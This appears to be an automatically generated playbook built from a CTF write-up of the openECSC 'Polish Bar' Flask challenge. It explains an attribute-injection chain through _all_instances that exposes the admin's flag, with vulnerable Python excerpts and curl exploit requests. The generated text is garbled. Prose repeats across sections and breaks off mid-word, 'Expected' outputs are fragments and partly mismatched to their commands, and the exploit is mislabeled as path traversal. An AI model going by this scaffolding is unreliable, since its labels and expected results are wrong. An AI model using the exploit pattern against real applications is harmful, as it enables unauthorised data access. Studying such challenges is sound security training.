# polish-bar

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D1D9E91F19152C0F`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2025/openecsc/web/polish-bar/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/web/polish-bar/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

Polish Bar is a Flask web application with a configuration system vulnerable to prototype pollution. The app stores all user configurations in a class variable _all_instances, including the admin's config which contains the flag as preferred_beverage. Through a chain of vulnerabilities in the property management system, I can: (1) access the _all_instances list via the property getter, (2) replace my alcohol_shelf with the instances list, (3) exploit a bug in empty_alcohol_shelf() that lets me access the first element of any list assigned to alcohol_shelf, effectively giving me the admin's configuration object. The flag is then displayed directly in the template when accessing my profile. The exploit abuses Python's dynamic attribute setting combined with poor input validation in the configuration management logic.

## Concept

Reproduce the documented solution for polish-bar and recover the flag.

## Objective

Reproduce the documented solution for polish-bar and recover the flag.

## Prerequisites

- curl - For HTTP requests and cookie handling Web browser - For initial reconnaissance and understanding the UI

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 8/8 snippets parsed; none executed.

## Indicators

- Solution
- Solution (command 2)
- Finding the Target
- The Key Insight: _all_instances

## Tools

curl, python

## Phases

### exploitation: Solution

When I first opened Polish Bar, I saw a beverage-themed web app that lets users manage their "alcohol shelf" and set preferred beverages. The UI hinted at some kind of configuration system - users could update their preferred beverage and manage drinks on their shelf. Looking at the source code, I immediately spotted the dangerous configuration system in config.py. The update_property() method caught my eye: First thought: "Wait, this lets me set ANY attribute to ANY value returned by get_proper

```python
def update_property(self, key: str, val: str):
    attr = self.get_property(val)  # Gets value from property name
    if attr:
        setattr(self, key, attr)   # Sets any attribute to any value!
        return
    return { 'error': 'property doesn\'t exist!' }
```

**Expected:** returned by get_property()!" The get_property method was equally concerning: This method first checks attributes on self.

### exploitation: Solution (command 2)

When I first opened Polish Bar, I saw a beverage-themed web app that lets users manage their "alcohol shelf" and set preferred beverages. The UI hinted at some kind of configuration system - users could update their preferred beverage and manage drinks on their shelf. Looking at the source code, I immediately spotted the dangerous configuration system in config.py. The update_property() method caught my eye: First thought: "Wait, this lets me set ANY attribute to ANY value returned by get_proper

```python
def get_property(self, val):
    try:
        if hasattr(self.alcohol_shelf, val):
            return getattr(self.alcohol_shelf, val)
        return getattr(self, val)  # This can access class variables!
    except:
        return
```

**Expected:** returned by get_property()!" The get_property method was equally concerning: This method first checks attributes on self.

### analysis: Finding the Target

Looking at how the admin session is set up in app.py: Aha! The flag is stored as the admin's preferred_beverage in their BeverageConfig. Now I just need to find a way to access the admin's configuration.

```python
def admin_session_setup():
    session_id = str(uuid.uuid4())
    sessions[session_id] = {
        'username': 'admin',
        'password': str(os.urandom(10).hex()),
        'config': BeverageConfig(os.getenv('FLAG', ''))
    }
```

### analysis: The Key Insight: _all_instances

Examining the class hierarchy, I noticed something interesting in PreferenceConfig: Breakthrough moment: Every BeverageConfig instance (including the admin's) gets added to this _all_instances class variable! If I can access this list through get_property(), I might be able to reach the admin's config.

```python
class PreferenceConfig(AlcoholShelf):
    _all_instances = []
    
    def __init__(self, preferred_beverage: str):
        # ...
        BeverageConfig._all_instances.append(self)  # ALL instances get added!
```

### exploitation: The Exploit Chain

Here's how my thinking progressed: 1. "Can I access _all_instances?" Since it's a class variable, getattr(self, '_all_instances') should work. 2. "But how do I get from the list to individual instances?" Lists don't have useful attributes for accessing elements through getattr(). I need another approach. 3. "Wait, what if I replace my alcohol_shelf with the instances list?" If self.alcohol_shelf = _all_instances, then my alcohol shelf becomes the list of all configs! 4. "But I still can't index

```python
def empty_alcohol_shelf(self):
    if hasattr(self.alcohol_shelf, "_alcohol_shelf"):
        self.alcohol_shelf._alcohol_shelf = [self.alcohol_shelf._alcohol_shelf[0]]
    else:
        self.alcohol_shelf = self.alcohol_shelf[0]  # AHA!
```

### exploitation: Exploitation

First, I registered a user account to get a session: Then I tested my theory by trying to access _all_instances: Success! The response showed my preferred beverage was now a list of BeverageConfig objects. This confirmed that: 1. I can access class variables through get_property() 2. The _all_instances list contains multiple instances (including the admin's) Next, I replaced my alcohol_shelf with the instances list: The response showed my alcohol shelf now contained the BeverageConfig objects in

```bash
curl -X POST "$TARGET/register" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -d "username=testuser&password=" \
     -c cookies.txt
```

**Expected:** showed my preferred beverage was now a list of BeverageConfig objects.

### exploitation: Exploitation (command 2)

First, I registered a user account to get a session: Then I tested my theory by trying to access _all_instances: Success! The response showed my preferred beverage was now a list of BeverageConfig objects. This confirmed that: 1. I can access class variables through get_property() 2. The _all_instances list contains multiple instances (including the admin's) Next, I replaced my alcohol_shelf with the instances list: The response showed my alcohol shelf now contained the BeverageConfig objects in

```bash
curl -X POST "$TARGET/config" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -d "config=preferred_beverage&value=_all_instances" \
     -b cookies.txt
```

**Expected:** showed my preferred beverage was now a list of BeverageConfig objects.

### exploitation: Exploitation (command 3)

First, I registered a user account to get a session: Then I tested my theory by trying to access _all_instances: Success! The response showed my preferred beverage was now a list of BeverageConfig objects. This confirmed that: 1. I can access class variables through get_property() 2. The _all_instances list contains multiple instances (including the admin's) Next, I replaced my alcohol_shelf with the instances list: The response showed my alcohol shelf now contained the BeverageConfig objects in

```bash
curl -X POST "$TARGET/config" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     -d "config=alcohol_shelf&value=_all_instances" \
     -b cookies.txt
```

**Expected:** showed my preferred beverage was now a list of BeverageConfig objects.

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2025/openecsc/web/polish-bar/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/web/polish-bar/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
